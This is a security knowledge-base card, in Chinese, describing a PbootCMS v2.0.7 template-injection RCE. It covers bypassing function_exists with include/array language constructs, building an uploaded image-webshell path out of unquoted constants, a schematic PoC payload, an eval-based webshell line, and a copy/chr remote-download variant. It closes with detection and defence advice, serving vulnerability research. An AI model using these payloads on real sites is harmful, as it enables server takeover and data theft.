---
id: web-php-rce-pbootcms-iflabel-include-language-construct-constant-path
title: PbootCMS pboot:if 模板注入：include/array 语言结构绕过 function_exists，裸常量与 __FILE__/PAGE 常量无引号拼图片马路径 getshell
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-iflabel-include-language-construct-bareword-path
tags:
- php
- pbootcms
- cms
- template-injection
- eval
- filter-bypass
- bareword-constant
- language-construct
- include
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: PbootCMS v2.0.7
verification:
  verified_by: V1191
  verified_at: '2026-12-13T21:52:23+08:00'
  notes: 已对照原文全文与全部14张截图核对：parserIfLabel 正则与黑名单、include/array 语言结构绕过 function_exists、PHP 裸常量当字符串、array(__FILE__)[0][-4]/[0][-21] 取点斜杠、PAGE 常量取数字、图片马上传路径与 include 落地 phpinfo 均与截图一致；通用化 copy%01/chr%01 变体按原文归属既有卡引用；affected_versions 按原文 v2.0.7；同 sink 与既有 v2.0.9/v3.0.1 卡版本与绕过点不同，dedup_review 理由成立
url: /docs/web/php/rce/web-php-rce-pbootcms-iflabel-include-language-construct-constant-path/
draft: false
kb_aliases:
- PbootCMS 模板注入 include 绕过
- 语言结构绕过 function_exists
- 无引号常量拼路径
- PAGE 常量取数字
- __FILE__ 常量取斜杠与点
- 图片马 include getshell
---

## 一句话结论

PbootCMS 的 `{pboot:if(...)}` 标签表达式会被拼进 `eval('if(...)')` 执行，解析器先用“函数名正则 + function_exists”与一段字面量黑名单拦截危险调用；但 `include`、`array` 是语言结构而不是函数，`function_exists` 返回假直接放行，于是可以在表达式里调用 `include()`。再用 PHP 7「未定义常量当字符串」的裸词特性，以及 `__FILE__` 常量里的 `.`、`/` 和分页类 `PAGE` 常量里的数字（来自 `?page=0123456789`），在完全不用引号的条件下拼出已上传图片马的路径传给 `include()`，包含即执行图片马中的 PHP 代码，getshell。

## 原理

- **求值 sink**：`apps/home/controller/ParserController.php` 的 `parserIfLabel()` 用正则提取 `{pboot:if(条件)}...{/pboot:if}` 中的条件，拼成 `eval('if(' . $条件 . '){...}else{...}')`。条件就是真实 PHP 代码，`eval` 是语言结构，不受 `disable_functions` 影响。
- **第一道检查为什么拦不住语言结构**：解析器用 `preg_match_all('/([\w]+)([\\\s]+)?\(/i', ...)` 找“单词 + 可选空白/反斜杠 + 左括号”，对提取到的词做 `function_exists($value)`，存在即标记危险。`include`、`array` 不是函数（是语言结构），`function_exists('include')` 为假，检查直接放行；`array()` 还能用来包装常量（`array(__FILE__)[0][...]`），避免“对常量直接取下标”报错。
- **第二道黑名单的版本边界**：v2.0.7 的黑名单拦截 `$_GET[`、`$_POST[`、`$_REQUEST[`、`$_COOKIE[`、`$_SESSION[`、`file_put_contents`、`fwrite`、`phpinfo`、`base64_decode`、反引号、`shell_exec`、`eval`、`system`、`exec`、`passthru`——**不拦** `include`、`copy`、`chr`、`array`、`__FILE__`、`PAGE`（后续版本才把这些加入黑名单）。同时全局 `htmlspecialchars`/`addslashes` 禁用了 `'"$}`、反引号、NUL 等字符，所以 payload 必须无引号构造。
- **无引号构造字符串**：PHP 7 中未定义常量会被当作同名裸字符串（仅告警；PHP 8 会抛 Error），且 `.` 是字符串连接符，于是 `s.tatic` = `"s"."tatic"` = `"static"`、`upload`、`image` 等目录名可直接写出；上传路径需要的 `/` 与 `.` 从 `__FILE__`（当前执行文件绝对路径，如 `/www/.../SearchController.php`）逐字符取：`array(__FILE__)[0][-4]` 得 `.`、`[0][-21]` 得 `/`；需要的数字从分页类常量 `PAGE` 取：`core/view/Paging.php` 中 `define('PAGE', $this->page)`，请求 `?page=0123456789` 后 `PAGE` 为字符串 `"0123456789"`，`array(PAGE)[0][n]` 即取到任意数字字符。
- **拼出图片马路径并包含**：把目录名、`__FILE__` 里的 `/` 与 `.`、`PAGE` 里的数字逐段连接，得到形如 `static/upload/image/<日期>/<文件名>.png` 的路径，放进 `include(...)`。`include` 不校验扩展名，图片马（GIF89a 头 + `<?php ... ?>`）中的 PHP 代码被执行。
- **为什么必须先上传图片马**：无引号构造能写出任意字母，但 `-`、`+` 等符号与长数字难以凭空生成；上传后的路径完全由已知字符集组成（字母、`/`、`.`、数字），正好可用上述常量拼出。上传接口返回图片相对路径，攻击者由此得知目录与文件名。
- **通用化变体（已由既有卡覆盖）**：在函数名与 `(` 之间插入 `\x00`/`\x01` 控制字符（如 `copy%01(`、`chr%01(`），函数名正则的字符类不包含这些控制符，匹配失败即放行，而 PHP 引擎允许名字与括号间出现 0x00–0x20；再配合 `copy(chr(...),chr(...))` 从远程下载 webshell。该 trick 在 2.0.9/3.0.1 卡中已有完整记录。

## 触发条件

- 攻击者可进入后台并编辑“公司信息/站点信息”等会被前台模板解析的字段（模板注入入口）。
- PHP 7.x（未定义常量转字符串；PHP 8 下裸常量抛 Error，无引号构造失效）。
- 上传功能允许上传带合法图片头的文件，上传目录可被 Web 访问；`include`、`array` 不在当前版本黑名单中。
- 能观测模板表达式输出（先用 `{pboot:if(1)}OK{/pboot:if}` 确认解析，用表达式回显 `__FILE__`/`PAGE` 以确定字符位置）。
- 分页类被调用（访问带分页的页面并传 `page=0123456789`）使 `PAGE` 常量按预期定义。

## 利用步骤

1. 后台公司信息字段写入 `{pboot:if(1)}OK{/pboot:if}`，前台页面出现 `OK` 确认模板注入。
2. 上传图片马（`GIF89a` 头 + `<?php @eval($_POST['x']);?>`），记录返回路径 `static/upload/image/<日期>/<文件名>.png`。
3. 用模板表达式回显调试字符来源：`__FILE__` 的负下标取 `.`/`/`，请求 `?page=0123456789` 让 `PAGE` 常量提供数字，确认各下标对应的字符。
4. 按“目录名裸常量 + `__FILE__` 字符 + `PAGE` 数字”拼出图片马路径，写入 `{pboot:if(include(<拼接表达式>))}...{/pboot:if}` 并保存。
5. 访问会渲染该字段且触发分页的前台页面，图片马被包含执行，访问图片马或直接以 `x` 参数执行命令。
6. 若当前版本黑名单已拦 `include`，改用函数名与括号间插控制字符的通用变体（`copy%01(chr%01(...),...)`）或其它既有绕过。

## PoC

```text
模板字段（结构示意，字符按目标 __FILE__/PAGE 的实际下标替换）：
{pboot:if(include(s.tatic.array(__FILE__)[0][0].upload.array(__FILE__)[0][0].image.array(__FILE__)[0][0].array(PAGE)[0][2]...png))}x{/pboot:if}

前置：
GET /?keyword=123&page=0123456789     # 使 PAGE = "0123456789"
上传图片马 → /static/upload/image/20200417/1587111957160139.png
```

说明：完整 payload 需按目标 `__FILE__` 内容与上传路径逐字符拼接；原文截图对具体文件名做了马赛克。PHP 8 下本手法失效。

## 变体与关联

- **控制字符绕过函数名检查**：[[web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback]]（`\x01` + 请求头回调）与 [[web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback]]（`\x01` + session 回调）已覆盖 `\x00-\x20` 隔断函数名与括号的通用 trick；本卡的区别是**完全不靠控制字符**，而是利用语言结构不被 function_exists 识别 + 无引号常量拼路径。
- **裸常量拼函数名**：[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]] 用 `(sys.tem)(...)` 在运行时拼出函数名；本卡用裸常量拼的是**字符串/路径**，并调用语言结构 `include`。
- **同 CMS 完整链**：[[web-php-rce-pbootcms-backup-sqlite-admin-template-rce]]（数据库下载拿后台 → 模板 RCE）与本卡共用“后台模板字段 → eval”链路，入口与绕过手法不同。
- **边界**：PHP 8 未定义常量抛错；后续版本黑名单加入 `include`/`copy`/`chr`/`__FILE__`，并把 `pboot:if` 标签做替换/转义，需要按版本换绕过；上传目录禁止脚本执行或对图片二次渲染会破坏图片马。

## 检测与防御

- **检测**：后台配置字段出现 `{pboot:if`、`include(`、`array(__FILE__)`、`array(PAGE)`、裸常量拼接形态；请求 `page` 参数为长数字串且随后模板输出包含路径片段；上传目录出现含 `<?php` 的图片文件；前台响应出现异常文件包含错误或图片马内容。
- **防御**：模板表达式改为受限 AST 白名单求值，禁止任意 PHP；黑名单对语言结构同样拦截（`include`/`require`/`eval`/`assert`），并在校验前归一化控制字符；PHP 8 消除未定义常量转字符串；上传目录禁止执行、图片二次渲染；`open_basedir` 限制包含范围；后台强口令与最小权限。
